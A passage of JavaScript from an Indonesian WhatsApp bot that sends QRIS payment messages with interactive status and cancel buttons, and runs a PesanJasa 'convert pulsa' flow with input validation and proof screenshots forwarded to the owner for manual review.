      if (Buffer.isBuffer(imageBuffer) && imageBuffer.length && nativeButtons.length) {
        try {
          const combined = await sendQrWithButtonsInteractive({
            conn,
            chat: m.chat,
            quoted: m,
            imageBuffer,
            bodyText: styleXeryuuReplyText(imageCaption || controlText || text || fallbackText || '📲 QRIS pembayaran'),
            footer: footer || 'Xeryuu-Md V18 × Sendrich • Transaksi',
            nativeButtons,
            proto,
            generateWAMessageFromContent,
            prepareWAMessageMedia,
            userJid: m.sender
          })
          if (combined?.sent && combined.message) {

            return {
              qrMessage: combined.message,
              controlMessage: combined.message,
              qrSent: true,
              controlSent: true,
              qrError: null,
              controlError: null,
              combined: true
            }
          }
        } catch (error) {
          console.error('[TRANSACTION QR+BUTTONS COMBINED]', error?.stack || error)

        }
      }

      const qrDelivery = await sendQrImageMessage({
        conn,
        chat: m.chat,
        quoted: m,
        imageBuffer,
        caption: styleXeryuuReplyText(imageCaption || text || '📲 QRIS pembayaran'),

        onError: error => console.error('[TRANSACTION QR IMAGE SEND]', error?.stack || error)
      })
      const qrMessage = qrDelivery.message || null
      const qrSent = Boolean(qrDelivery.sent)

      const qrWarning = qrSent
        ? ''
        : `\n\n⚠️ Gambar QRIS belum berhasil dikirim. Jangan membayar melalui QR lain. Gunakan link invoice resmi jika tersedia, atau minta owner memeriksa referensi transaksi.\n\nDetail teknis: ${String(qrDelivery.error?.message || 'pengiriman gambar tidak terkonfirmasi').slice(0, 500)}`
      const fallbackBase = String(fallbackText || text || 'Informasi transaksi')
      const bodyBase = qrSent ? String(controlText || text || 'Informasi transaksi') : fallbackBase
      const noQrBodyBase = bodyBase
        .replace(/1\.\s*Scan QRIS di atas menggunakan aplikasi pembayaran\.?/gi, '')
        .replace(/Scan QRIS(?: di atas| untuk membayar)?(?: pesanan ini)?\.?/gi, '')
      const visibleQrWarning = !qrSent &&
        /(?:QRIS|gambar QR).{0,50}(?:belum|tidak|gagal|tersedia|ditampilkan|dirender|berhasil dikirim)/i.test(noQrBodyBase)
        ? ''
        : qrWarning
      const body = styleXeryuuReplyText(`${noQrBodyBase}${visibleQrWarning}`)
      const fallback = styleXeryuuReplyText(
        `${fallbackBase.replace(/1\.\s*Scan QRIS di atas menggunakan aplikasi pembayaran\.?/gi, '').replace(/Scan QRIS(?: di atas| untuk membayar)?(?: pesanan ini)?\.?/gi, '')}${visibleQrWarning}\n\nJika tombol tidak muncul, gunakan perintah manual yang tercantum di atas.`
      )
      let controlMessage = null

      try {
        if (!proto?.Message?.InteractiveMessage?.fromObject || !nativeButtons.length) {
          controlMessage = await conn.sendMessage(m.chat, { text: body }, { quoted: m })
        } else {
          const waMessage = generateWAMessageFromContent(m.chat, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: proto.Message.InteractiveMessage.fromObject({
                  body: proto.Message.InteractiveMessage.Body.fromObject({ text: body }),
                  contextInfo: makeXeryuuReplyContextInfo(),
                  footer: proto.Message.InteractiveMessage.Footer.fromObject({
                    text: String(footer || 'Xeryuu-Md V18 × Sendrich • Transaksi')
                  }),
                  nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                    buttons: nativeButtons,
                    messageParamsJson: '{}'
                  })
                })
              }
            }
          }, { quoted: m, userJid: m.sender })
          await conn.relayMessage(m.chat, waMessage.message, { messageId: waMessage.key.id })
          controlMessage = waMessage
        }
      } catch (error) {
        console.error('[TRANSACTION CONTROL BUTTONS]', error?.stack || error)
        try {
          controlMessage = await conn.sendMessage(m.chat, {
            text: fallback,
            contextInfo: makeXeryuuReplyContextInfo()
          }, { quoted: m })
        } catch (richFallbackError) {
          console.error('[TRANSACTION CONTROL RICH FALLBACK]', richFallbackError?.message || richFallbackError)
          try {
            controlMessage = await conn.sendMessage(m.chat, { text: fallback }, { quoted: m })
          } catch (plainFallbackError) {
            console.error('[TRANSACTION CONTROL PLAIN FALLBACK]', plainFallbackError?.message || plainFallbackError)
          }
        }
      }

      if (qrDelivery.error && !controlMessage) {
        console.error('[TRANSACTION QR DELIVERY FAILED]', qrDelivery.error?.message || qrDelivery.error)
      }
      return {
        qrMessage,
        controlMessage,
        qrSent,
        controlSent: Boolean(controlMessage),
        qrError: qrDelivery.error || null,
        combined: false
      }
    }

    const sendPaymentProgressNotice = async (text) => {
      try {
        return await conn.sendMessage(m.chat, { text: String(text || '⏳ Menyiapkan invoice pembayaran...') }, { quoted: m })
      } catch (error) {
        console.error('[PAYMENT PROGRESS NOTICE]', error?.stack || error)
        return null
      }
    }

    const sendDepositInteractive = async (tx, imageBuffer, captionText) => {
      const ref = String(tx?.merchantRef || '')
      if (!ref) throw new Error('Kode transaksi deposit tidak tersedia.')

      const status = String(tx.status || '').toUpperCase()
      const canCancel = !['PAID', 'SUCCESS', 'SETTLED', 'REFUNDED', 'FAILED', 'EXPIRED', 'CANCELED', 'CANCELLED'].includes(status)
      const actionText = canCancel
        ? 'Pilih tombol di bawah untuk cek status atau batalkan deposit. Jika pembatalan berhasil, pesan QRIS ini akan dihapus.'
        : 'Invoice sudah tidak menunggu pembayaran. Gunakan tombol Cek Status untuk melihat hasil terbaru.'
      const qrWarning = Buffer.isBuffer(imageBuffer) && imageBuffer.length
        ? ''
        : `\n\n⚠️ Gambar QRIS belum berhasil dibuat dari respons gateway. Invoice belum berarti lunas; jangan membayar lewat QR lain. ${tx.checkoutUrl ? `Gunakan link invoice resmi ini: ${tx.checkoutUrl}` : `Simpan invoice ${ref} dan hubungi owner untuk memeriksa data QRIS.`}`
      const displayCaption = qrWarning
        ? `${String(captionText || '').replace(/Scan QRIS untuk membayar\.?/gi, '').trim()}${qrWarning}`
        : captionText
      const combinedText = `${displayCaption}\n\n${actionText}`
      const buttons = [{ title: '🔄 Cek Status', id: `${prefix}depositstatus ${ref}` }]
      if (canCancel) buttons.push({ title: '❌ Batalkan Deposit', id: `${prefix}depositcancel ${ref}` })
      const manualCommands = `Perintah manual: ${prefix}depositstatus ${ref}${canCancel ? ` atau ${prefix}depositcancel ${ref}` : ''}`
      const fallbackText = `${combinedText}\n\n${manualCommands}`

      const delivery = await sendTransactionControlInteractive({
        text: combinedText,
        controlText: `${Buffer.isBuffer(imageBuffer) && imageBuffer.length ? actionText : displayCaption + '\n\n' + actionText}\n\n${manualCommands}`,
        imageCaption: `${captionText}\n\n${actionText}\n\n${manualCommands}`,
        imageBuffer: Buffer.isBuffer(imageBuffer) && imageBuffer.length ? imageBuffer : null,
        footer: 'Xeryuu-Md V18 × Sendrich • Deposit QRIS',
        buttons,
        fallbackText
      })
      await persistQrMessageReferences(ref, delivery.qrMessage, delivery.controlMessage)
      return delivery
    }

    const sendStoreOrderInteractive = async (order, imageBuffer, captionText) => {
      const ref = String(order?.ref || '').trim()
      if (!ref) throw new Error('Referensi order Store tidak tersedia.')

      const payment = order.paymentRef ? depositService.get(order.paymentRef) : null
      const paymentState = String(payment?.status || order.paymentStatus || '').toUpperCase()
      const orderState = String(order.status || '').toUpperCase()
      const canCancel = !['PAID', 'SUCCESS', 'SETTLED', 'REFUNDED', 'FAILED', 'EXPIRED', 'CANCELED', 'CANCELLED', 'DONE', 'PROCESSING', 'PAID_WAITING_FULFILLMENT'].includes(paymentState) &&
        !['CANCELED', 'CANCELLED', 'DONE', 'PROCESSING', 'PAID_WAITING_FULFILLMENT'].includes(orderState)
      const actionText = canCancel
        ? 'Pilih tombol di bawah untuk cek status pembayaran atau batalkan order. Jika pembatalan berhasil, pesan QRIS ini akan dihapus.'
        : 'Pembayaran sudah terverifikasi atau order tidak lagi bisa dibatalkan. Gunakan tombol Cek Status untuk melihat hasil terbaru.'
      const qrWarning = Buffer.isBuffer(imageBuffer) && imageBuffer.length
        ? ''
        : `\n\n⚠️ Gambar QRIS belum berhasil dibuat dari respons gateway. Status order tetap menunggu verifikasi; jangan membayar melalui QR lain. ${payment?.checkoutUrl ? `Gunakan link invoice resmi ini: ${payment.checkoutUrl}` : `Simpan referensi ${ref} dan hubungi owner untuk memeriksa data QRIS.`}`
      const displayCaption = qrWarning
        ? `${String(captionText || '').replace(/(?:1\.\s*)?Scan QRIS(?: di atas)?(?: menggunakan aplikasi pembayaran)?\.?/gi, '').trim()}${qrWarning}`
        : captionText
      const combinedText = `${displayCaption}\n\n${actionText}`
      const buttons = [{ title: '🔄 Cek Status', id: `${prefix}orderstatus ${ref}` }]
      if (canCancel) buttons.push({ title: '❌ Batalkan Order', id: `${prefix}ordercancel ${ref}` })
      const manualCommands = `Perintah manual: ${prefix}orderstatus ${ref}${canCancel ? ` atau ${prefix}ordercancel ${ref}` : ''}`
      const fallbackText = `${combinedText}\n\n${manualCommands}`

      const delivery = await sendTransactionControlInteractive({
        text: combinedText,
        controlText: `${Buffer.isBuffer(imageBuffer) && imageBuffer.length ? actionText : displayCaption + '\n\n' + actionText}\n\n${manualCommands}`,
        imageCaption: `${captionText}\n\n${actionText}\n\n${manualCommands}`,
        imageBuffer: Buffer.isBuffer(imageBuffer) && imageBuffer.length ? imageBuffer : null,
        footer: 'Xeryuu-Md V18 × Sendrich • Store QRIS',
        buttons,
        fallbackText
      })
      if (order.paymentRef) await persistQrMessageReferences(order.paymentRef, delivery.qrMessage, delivery.controlMessage)
      return delivery
    }

    const convertPulsaSessionForCurrentUser = () => {
      const session = convertPulsaService.getSession('whatsapp', m.sender)
      if (!session || String(session.chatId || '') !== String(m.chat || '') || m.isGroup) return null
      return session
    }
    const saveConvertPulsaSession = patch => convertPulsaService.setSession('whatsapp', m.sender, {
      ...(convertPulsaSessionForCurrentUser() || {}),
      ...(patch || {}),
      chatId: m.chat,
      expiresAt: Date.now() + 15 * 60 * 1000
    })
    const safeConvertOperators = operators => (Array.isArray(operators) ? operators : []).map(({ raw, ...item }) => item)
    const safeConvertPayoutMethods = methods => (Array.isArray(methods) ? methods : []).map(({ raw, ...item }) => item)
    const convertRateLabel = operator => operator?.rate == null ? 'Kurs mengikuti provider' : `${(Number(operator.rate) * 100).toFixed(2).replace(/\.00$/, '')}%`

    const sendConvertPulsaWaQuickReplyMenu = async options => {
      const safeOptions = options && typeof options === 'object' ? { ...options } : {}

      const imageBuffer = Buffer.isBuffer(safeOptions.imageBuffer) ? safeOptions.imageBuffer : null
      return sendWaQuickReplyMenu({ ...safeOptions, imageBuffer })
    }

    const sendConvertPulsaWaListMenu = async options => {
      const safeOptions = options && typeof options === 'object' ? { ...options } : {}
      const imageBuffer = Buffer.isBuffer(safeOptions.imageBuffer) ? safeOptions.imageBuffer : null
      return sendWaListMenu({ ...safeOptions, imageBuffer, artworkKey: '' })
    }

    const showConvertPulsaOperators = async (page = 0) => {
      if (m.isGroup)
        return replyV1('🔒 Demi keamanan nomor dan data penerima, fitur convert pulsa hanya dapat digunakan melalui chat pribadi bot.')
      if (!convertPulsaService.ready())
        return replyV1('❌ API PesanJasa belum siap. Isi API key di global.convertPulsaConfig pada settings.js atau environment PESANJASA_CONVERT_API_KEY, lalu restart bot.')
      try {
        const rateData = await convertPulsaService.getRates()
        const operators = safeConvertOperators(rateData.operators)
        const payoutMethods = safeConvertPayoutMethods(rateData.payoutMethods)
        if (!operators.length) return replyV1('❌ PesanJasa belum mengembalikan operator aktif. Tidak ada order dibuat.')
        saveConvertPulsaSession({ step: 'operator', operators, payoutMethods, page: 0, operatorId: '', amount: null, requestedAt: null })
        const pageSize = 7
        const totalPages = Math.max(1, Math.ceil(operators.length / pageSize))
        const currentPage = Math.max(0, Math.min(totalPages - 1, Math.floor(Number(page) || 0)))
        const visible = operators.slice(currentPage * pageSize, (currentPage + 1) * pageSize)
        const rows = visible.map((operator, offset) => ({
          title: `${operator.available ? '🟢' : '🔴'} ${operator.name}`.slice(0, 24),
          description: `${convertRateLabel(operator)} • ${operator.minAmount ? `Min Rp${convertPulsaService.formatMoney(operator.minAmount)}` : 'Min sesuai provider'}`.slice(0, 72),
          id: `${prefix}cpoperator ${currentPage * pageSize + offset}`
        }))
        if (currentPage > 0)
          rows.push(
            {
              title: '⬅️ Sebelumnya',
              description: `Halaman ${currentPage}/${totalPages}`,
              id: `${prefix}cppage ${currentPage - 1}`
            }
          )
        if (currentPage < totalPages - 1)
          rows.push(
            {
              title: '➡️ Berikutnya',
              description: `Halaman ${currentPage + 2}/${totalPages}`,
              id: `${prefix}cppage ${currentPage + 1}`
            }
          )
        rows.push({ title: '❌ Tutup menu', description: 'Batalkan draft transaksi', id: `${prefix}cpcancel` })
        const body = `╭─═⪩ 💱 CONVERT PULSA ⪨═─╮\n` +
          `│ Provider: PESANJASA\n` +
          `│ Operator tersedia: ${operators.filter(item => item.available).length}/${operators.length}\n` +
          `│ Pilih operator pada daftar di bawah.\n` +
          `\n\n` +
          `Kurs, nominal minimum/maksimum, dan status operator mengikuti data terbaru provider. Operator offline tidak bisa dipilih untuk transaksi.`
        return sendConvertPulsaWaListMenu({
          text: body,
          title: 'Pilih operator',
          footer: 'Xeryuu-MD × Sendrich • PesanJasa',
          artworkKey: 'store',
          sections: [{ title: 'Operator dari API PesanJasa', rows: rows.filter((row, index) => index < 10) }],
          fallbackText: `${body}\n\n${operators.map((op, i) => `${i + 1}. ${op.name} — ${convertRateLabel(op)} (${op.available ? 'tersedia' : 'offline'})`).join('\n')}\n\nGunakan ${prefix}cpoperator <nomor pilihan>.`
        })
      } catch (error) {
        console.error('[CONVERT PULSA RATES]', error?.stack || error)
        return replyV1(`❌ Gagal mengambil kurs PesanJasa: ${error?.message || error}\nBelum ada transaksi yang dibuat.`)
      }
    }

    const showConvertPulsaPayoutMethods = async (session, page = 0) => {
      const methods = safeConvertPayoutMethods(session?.payoutMethods)
      if (!methods.length) {
        convertPulsaService.clearSession('whatsapp', m.sender)
        return replyV1('❌ API /rates PesanJasa tidak mengembalikan daftar metode pencairan yang dapat dikenali. Demi menghindari salah tujuan, pilihan e-wallet tidak dibuat secara manual. Periksa respons/API provider atau hubungi PesanJasa.')
      }
      const pageSize = 7
      const totalPages = Math.max(1, Math.ceil(methods.length / pageSize))
      const currentPage = Math.max(0, Math.min(totalPages - 1, Math.floor(Number(page) || 0)))
      saveConvertPulsaSession({ step: 'payout', payoutMethods: methods, payoutPage: currentPage })
      const visible = methods.slice(currentPage * pageSize, (currentPage + 1) * pageSize)
      const rows = visible.map((method, offset) => ({
        title: `💳 ${method.label || method.value}`.slice(0, 24),
        description: 'Metode yang dikembalikan oleh PesanJasa',
        id: `${prefix}cppayout ${currentPage * pageSize + offset}`
      }))
      if (currentPage > 0)
        rows.push(
          {
            title: '⬅️ Sebelumnya',
            description: `Halaman ${currentPage}/${totalPages}`,
            id: `${prefix}cppayoutpage ${currentPage - 1}`
          }
        )
      if (currentPage < totalPages - 1)
        rows.push(
          {
            title: '➡️ Berikutnya',
            description: `Halaman ${currentPage + 2}/${totalPages}`,
            id: `${prefix}cppayoutpage ${currentPage + 1}`
          }
        )
      rows.push({ title: '❌ Batalkan draft', description: 'Tidak membuat transaksi', id: `${prefix}cpcancel` })
      return sendConvertPulsaWaListMenu({
        text: `╭─═⪩ 💸 TUJUAN PENCAIRAN ⪨═─╮\n` +
          `│ Operator: ${session.operatorName}\n` +
          `│ Nominal pulsa: Rp${convertPulsaService.formatMoney(session.amount)}\n` +
          `│ Estimasi diterima: ${session.estimatedAmount == null ? 'Belum tersedia' : `Rp${convertPulsaService.formatMoney(session.estimatedAmount)}`}\n` +
          `\n\nPilih metode yang benar-benar diberikan oleh API PesanJasa. Estimasi bukan jaminan nominal final; nominal akhir mengikuti provider.`,
        title: 'Pilih e-wallet',
        footer: 'Xeryuu-MD × Sendrich • Pencairan',
        sections: [{ title: 'Metode pencairan provider', rows: rows.slice(0, 10) }],
        fallbackText: `${methods.map((method, i) => `${i + 1}. ${method.label || method.value}`).join('\n')}\n\nPilih dengan ${prefix}cppayout <nomor>.`
      })
    }

    const convertPulsaSetAmount = async rawAmount => {
      const session = convertPulsaSessionForCurrentUser()
      if (!session || !['amount', 'operator'].includes(String(session.step || '')))
        return replyV1(`Pilih operator terlebih dahulu melalui ${prefix}convertpulsa.`)
      const operator = (session.operators || []).find(item => String(item.id) === String(session.operatorId))
      if (!operator) return replyV1(`❌ Sesi operator tidak valid. Mulai ulang dengan ${prefix}convertpulsa.`)
      if (!operator.available)
        return replyV1('❌ Operator sedang offline/maintenance menurut API PesanJasa. Pilih operator lain.')
      const amount = convertPulsaService.amountValue(rawAmount)
      if (!Number.isSafeInteger(amount) || amount <= 0)
        return replyV1('❌ Nominal pulsa tidak valid. Masukkan angka, misalnya 50000.')
      if (operator.minAmount != null && amount < operator.minAmount)
        return replyV1(`❌ Nominal di bawah minimum provider: Rp${convertPulsaService.formatMoney(operator.minAmount)}.`)
      if (operator.maxAmount != null && amount > operator.maxAmount)
        return replyV1(`❌ Nominal melewati maksimum provider: Rp${convertPulsaService.formatMoney(operator.maxAmount)}.`)
      try {
        const result = await convertPulsaService.calculate(operator.id, amount)
        const methods = safeConvertPayoutMethods(session.payoutMethods)
        const updated = saveConvertPulsaSession({
          step: 'payout', amount, estimatedAmount: result.estimatedAmount, fee: result.fee, rate: result.rate,
          payoutMethods: methods, calculationAt: Date.now()
        })
        return showConvertPulsaPayoutMethods(updated, 0)
      } catch (error) {
        console.error('[CONVERT PULSA CALCULATE]', error?.stack || error)
        return replyV1(`❌ Gagal menghitung kurs melalui PesanJasa: ${error?.message || error}\nBelum ada order dibuat atau pulsa dikirim.`)
      }
    }

    const handleConvertPulsaTextInput = async value => {
      const session = convertPulsaSessionForCurrentUser()
      if (!session || m.key?.fromMe) return false
      const input = String(value || '').trim()
      if (!input) return true
      if (session.step === 'amount' || session.step === 'operator') {
        await convertPulsaSetAmount(input)
        return true
      }
      if (session.step === 'payout_number') {
        const number = input.replace(/[\s-]/g, '')
        if (!/^\d{6,30}$/.test(number)) {
          await replyV1('❌ Nomor rekening/e-wallet harus berupa 6–30 digit angka. Coba lagi atau tekan Batalkan draft.')
          return true
        }
        saveConvertPulsaSession({ step: 'payout_name', payoutAccountNumber: number })
        await sendConvertPulsaWaQuickReplyMenu({
          text: `✅ Nomor tujuan tersimpan untuk draft ini.\n\nSekarang masukkan nama pemilik e-wallet/rekening persis sesuai akun tujuan.`,
          footer: 'Xeryuu-MD × Sendrich • Data Penerima',
          buttons: [{ title: '❌ Batalkan draft', id: `${prefix}cpcancel` }],
          fallbackText: `Masukkan nama pemilik akun. Untuk membatalkan ketik ${prefix}cpcancel.`
        })
        return true
      }
      if (session.step === 'payout_name') {
        if (input.length < 2 || input.length > 80 || /[\r\n<>]/.test(input)) {
          await replyV1('❌ Nama pemilik akun harus 2–80 karakter dan tidak boleh berisi baris baru atau tanda < >. Coba lagi.')
          return true
        }
        saveConvertPulsaSession({ step: 'sender_phone', payoutAccountName: input })
        await sendConvertPulsaWaQuickReplyMenu({
          text: `✅ Nama penerima tersimpan.\n\nSekarang masukkan nomor HP yang akan mengirim pulsa (nomor asal pulsa). Pastikan nomor ini benar.`,
          footer: 'Xeryuu-MD × Sendrich • Data Pengirim',
          buttons: [{ title: '❌ Batalkan draft', id: `${prefix}cpcancel` }],
          fallbackText: `Masukkan nomor HP pengirim pulsa. Untuk membatalkan ketik ${prefix}cpcancel.`
        })
        return true
      }
      if (session.step === 'sender_phone') {
        const number = input.replace(/[\s-]/g, '')
        if (!/^\d{8,15}$/.test(number)) {
          await replyV1('❌ Nomor pengirim harus 8–15 digit angka, gunakan kode negara bila perlu. Coba lagi.')
          return true
        }
        const confirmed = saveConvertPulsaSession({ step: 'confirm', senderPhoneNumber: number })
        const estimate = confirmed.estimatedAmount == null ? 'Belum tersedia dari API' : `Rp${convertPulsaService.formatMoney(confirmed.estimatedAmount)}`
        await sendConvertPulsaWaQuickReplyMenu({
          text: `╭─═⪩ ✅ KONFIRMASI CONVERT ⪨═─╮\n` +
            `│ Operator: ${confirmed.operatorName}\n` +
            `│ Pulsa: Rp${convertPulsaService.formatMoney(confirmed.amount)}\n` +
            `│ Estimasi bersih: ${estimate}\n` +
            `│ Pencairan: ${confirmed.payoutMethodLabel}\n` +
            `│ Nomor tujuan: ${confirmed.payoutAccountNumber}\n` +
            `│ Nama penerima: ${confirmed.payoutAccountName}\n` +
            `│ Nomor pengirim: ${confirmed.senderPhoneNumber}\n` +
            `\n\n` +
            `Periksa seluruh data. Pesanan provider baru dibuat setelah menekan Buat Pesanan. Jangan mengirim pulsa sebelum bot memberikan instruksi resmi dari PesanJasa.`,
          footer: 'Xeryuu-MD × Sendrich • Konfirmasi',
          buttons: [
            { title: '✅ Buat Pesanan', id: `${prefix}cpcreate` },
            { title: '❌ Batalkan draft', id: `${prefix}cpcancel` }
          ],
          fallbackText: `Periksa data di atas, lalu ketik ${prefix}cpcreate untuk membuat pesanan atau ${prefix}cpcancel untuk membatalkan draft.`
        })
        return true
      }
      return false
    }

    const convertPulsaProofAllowed = tx => convertPulsaService.canSubmitProof(tx)

    const convertPulsaProofStatusLabel = tx => {
      const count = Math.max(0, Math.floor(Number(tx?.proofCount) || 0))
      if (count > 0 && tx?.proofStatus === 'FORWARDED_TO_ADMIN')
        return `Diteruskan ke owner untuk pemeriksaan manual (${count}/3)`
      return 'Belum dikirim (opsional)'
    }

    const startConvertPulsaProof = async rawRef => {
      if (m.isGroup) return replyV1('🔒 Bukti transaksi convert pulsa hanya dapat dikirim melalui chat pribadi bot.')
      const ref = String(rawRef || '').trim().toUpperCase()
      if (!ref) return replyV1(`Contoh: ${prefix}cpbukti CPX...`)
      const tx = convertPulsaService.findOrder(ref)
      if (!tx || tx.channel !== 'whatsapp' || tx.userId !== m.sender)
        return replyV1('❌ Referensi tidak ditemukan atau bukan milik akun kamu.')
      if (!convertPulsaProofAllowed(tx))
        return replyV1('⚠️ Bukti hanya bisa dikirim untuk order PesanJasa aktif yang sudah memiliki instruksi resmi. Cek status terlebih dahulu; jangan kirim pulsa jika nomor tujuan belum muncul.')
      if (Number(tx.proofCount || 0) >= 3)
        return replyV1('Batas 3 bukti untuk transaksi ini sudah tercapai. Hubungi owner untuk bantuan lanjutan.')
      if (Date.now() - Number(tx.proofSubmittedAt || 0) < 15000)
        return replyV1('Bukti baru saja dikirim. Tunggu sebentar sebelum mengirim bukti berikutnya.')
      const previousSession = convertPulsaSessionForCurrentUser()
      const proofReturnStep = previousSession && previousSession.step !== 'proof_upload' && !previousSession.requestedAt
        ? String(previousSession.step || '')
        : ''
      saveConvertPulsaSession({ step: 'proof_upload', proofRef: tx.ref, proofReturnStep })
      const text = `╭─═⪩ 🧾 KIRIM BUKTI TRANSFER ⪨═─╮
` +
        `│ Referensi: ${tx.ref}
` +
        `│ Provider: PESANJASA
` +
        `│ Status provider: ${convertPulsaStatusLabel(tx.status)}
` +
        `

` +
        `Kirim screenshot bukti transfer pulsa sebagai FOTO pada chat ini. Bukti hanya diteruskan ke owner Xeryuu untuk bantuan/review manual; dokumentasi API PesanJasa yang tersedia tidak menyediakan endpoint upload bukti. Pengiriman bukti tidak mengubah status provider atau dianggap sebagai verifikasi otomatis.`
      return sendConvertPulsaWaQuickReplyMenu({
        text, stage: 'BUKTI TRANSFER', footer: 'Xeryuu-MD × Sendrich • Bukti Convert Pulsa',
        buttons: [{ title: '❌ Batal kirim bukti', id: `${prefix}cpcancelproof` }],
        fallbackText: `Kirim screenshot bukti sebagai foto. Bukti diteruskan ke owner untuk review manual, bukan diunggah ke API provider. Batalkan: ${prefix}cpcancelproof.`
      })
    }

    const resolveOwnerWhatsAppJid = () => {
      const rawOwner = Array.isArray(global.owner) ? global.owner[0] : global.owner
      const raw = String(rawOwner || '').trim()
      if (!raw) return ''
      if (/@s\.whatsapp\.net$|@g\.us$/i.test(raw)) return raw
      const digits = raw.replace(/\D/g, '')
      return digits.length >= 8 ? `${digits}@s.whatsapp.net` : ''
    }

    const unwrapWhatsAppMessageContent = input => {
      let content = input?.message || input || {}
      for (let depth = 0; depth < 5; depth++) {
        const next = content?.ephemeralMessage?.message ||
          content?.viewOnceMessage?.message ||
          content?.viewOnceMessageV2?.message ||
          content?.documentWithCaptionMessage?.message
        if (!next) break
        content = next
      }
      return content
    }

    const readConvertPulsaProofImage = async imageMessage => {
      const announced = Number(imageMessage?.fileLength || 0)
      const maxBytes = 8 * 1024 * 1024
      if (announced > maxBytes) throw new Error('Ukuran bukti terlalu besar. Kirim foto maksimal 8 MB.')
      const stream = await downloadContentFromMessage(imageMessage, 'image')
      const chunks = []
      let total = 0
      for await (const chunk of stream) {
        const item = Buffer.from(chunk)
        total += item.length
        if (total > maxBytes) throw new Error('Ukuran bukti terlalu besar. Kirim foto maksimal 8 MB.')
        chunks.push(item)
      }
      const buffer = Buffer.concat(chunks)
      if (!buffer.length) throw new Error('Foto bukti kosong atau tidak bisa dibaca. Coba kirim ulang sebagai foto biasa.')
      return buffer
    }

    // Media kiriman user untuk fitur yang sedang menunggu (cekqr).
    // fromMe BUKAN alasan membuang pesan: di chat "kirim pesan ke diri sendiri" semua kiriman user
    // berstatus fromMe. Yang dibuang hanya pesan yang dikirim bot sendiri.
    const handleCekQrMedia = async inboundMessage => {
      if (!inboundMessage || !bolehProsesMedia(conn, inboundMessage)) return false
      if (!cekQr.hasSession(inboundMessage.chat, inboundMessage.sender)) return false

      const content = unwrapWhatsAppMessageContent(inboundMessage)
      return cekQr.handleMedia({ conn, m: inboundMessage, content, download: downloadContentFromMessage, reply: replyV1 })
    }

    const handleAudioStickerMedia = async inboundMessage => {
      if (!inboundMessage || !bolehProsesMedia(conn, inboundMessage)) return false
      if (!audioSticker.hasPendingFor(inboundMessage, conn)) return false

      const content = unwrapWhatsAppMessageContent(inboundMessage)
      return audioSticker.handleMedia({ conn, m: inboundMessage, content, download: downloadContentFromMessage, reply: replyV1 })
    }

    const handleConvertPulsaProofMedia = async inboundMessage => {
      if (!inboundMessage || inboundMessage.key?.fromMe || inboundMessage.isGroup) return false
      const session = convertPulsaSessionForCurrentUser()
      if (!session || session.step !== 'proof_upload') return false
      const content = unwrapWhatsAppMessageContent(inboundMessage)
      const imageMessage = content?.imageMessage || inboundMessage.msg?.imageMessage
      if (!imageMessage) return false
      const ref = String(session.proofRef || '').trim().toUpperCase()
      const tx = convertPulsaService.findOrder(ref)
      const restoreSession = () => {
        const returnStep = String(session.proofReturnStep || '')
        if (returnStep) saveConvertPulsaSession({ step: returnStep, proofRef: '', proofReturnStep: '' })
        else convertPulsaService.clearSession('whatsapp', inboundMessage.sender)
      }
      if (!tx || tx.channel !== 'whatsapp' || tx.userId !== inboundMessage.sender || !convertPulsaProofAllowed(tx)) {
        restoreSession()
        await replyV1('⚠️ Sesi bukti tidak valid, instruksi resmi belum tersedia, atau order sudah tidak aktif. Status PesanJasa tidak diubah. Cek status/riwayat terlebih dahulu.')
        return true
      }
      if (Number(tx.proofCount || 0) >= 3 || Date.now() - Number(tx.proofSubmittedAt || 0) < 15000) {
        await replyV1('⚠️ Batas bukti sudah tercapai atau bukti sebelumnya baru saja dikirim. Tidak ada file baru yang diteruskan. Cek status transaksi atau hubungi owner.')
        return true
      }
      const ownerJid = resolveOwnerWhatsAppJid()
      if (!ownerJid) {
        await replyV1('❌ Kontak owner belum terkonfigurasi dengan benar. Bukti belum diteruskan dan status transaksi tidak diubah.')
        return true
      }

      let proofClaim = null
      let forwarded = false
      let updated = null
      try {
        proofClaim = convertPulsaService.claimProof(tx.ref, { channel: 'whatsapp', submitter: inboundMessage.sender })
        const buffer = await readConvertPulsaProofImage(imageMessage)
        const caption = `🧾 BUKTI CONVERT PULSA — REVIEW MANUAL
Referensi lokal: ${tx.ref}
Referensi PesanJasa: ${tx.providerTrxId}
Operator: ${tx.operatorName || '-'}
Nominal pulsa: Rp${convertPulsaService.formatMoney(tx.amount)}
Status provider: ${convertPulsaStatusLabel(tx.status)}
Pengirim WhatsApp: ${inboundMessage.sender}
Catatan: bukti bot-side untuk review manual; tidak dikirim ke API PesanJasa.`
        await conn.sendMessage(ownerJid, { image: buffer, caption })
        forwarded = true
        updated = convertPulsaService.recordProof(tx.ref, {
          channel: 'whatsapp', submitter: inboundMessage.sender, claimToken: proofClaim.token
        })
      } catch (error) {
        if (proofClaim?.token) {
          try { convertPulsaService.releaseProofClaim(tx.ref, proofClaim.token) } catch (releaseError) {
            console.error('[CONVERT PULSA PROOF RELEASE WA]', releaseError?.stack || releaseError)
          }
        }
        console.error('[CONVERT PULSA PROOF WA]', error?.stack || error)
        if (forwarded) {
          restoreSession()
          await replyV1(`⚠️ Owner sudah menerima foto untuk review manual, tetapi metadata bukti tidak berhasil disimpan: ${error?.message || error}. Status PesanJasa tidak diubah. Referensi: ${tx.ref}. Jangan kirim pulsa ulang.`)
        } else {
          await replyV1(`❌ Bukti belum diteruskan ke owner: ${error?.message || error}. Sesi upload tetap aktif agar kamu bisa mencoba lagi. Status PesanJasa tidak diubah.`)
        }
        return true
      }

      restoreSession()
      try {
        await sendConvertPulsaTransaction(updated)
      } catch (error) {
        console.error('[CONVERT PULSA PROOF WA STATUS VIEW]', error?.stack || error)
        await replyV1(`✅ Bukti telah diteruskan ke owner untuk pemeriksaan manual. Status provider tidak berubah otomatis. Referensi: ${updated.ref}. Gunakan ${prefix}cpstatus ${updated.ref} untuk memeriksa status.`)
      }
      return true
    }

    const formatConvertPulsaTransaction = tx => {
      const status = String(tx?.status || 'UNKNOWN').toUpperCase()
      let text = `╭─═⪩ 💱 STATUS CONVERT PULSA ⪨═─╮\n` +
        `│ Ref lokal: ${tx.ref}\n` +
        `│ Ref provider: ${tx.providerTrxId || '-'}\n` +
        `│ Operator: ${tx.operatorName || '-'}\n` +
        `│ Pulsa: Rp${convertPulsaService.formatMoney(tx.amount)}\n` +
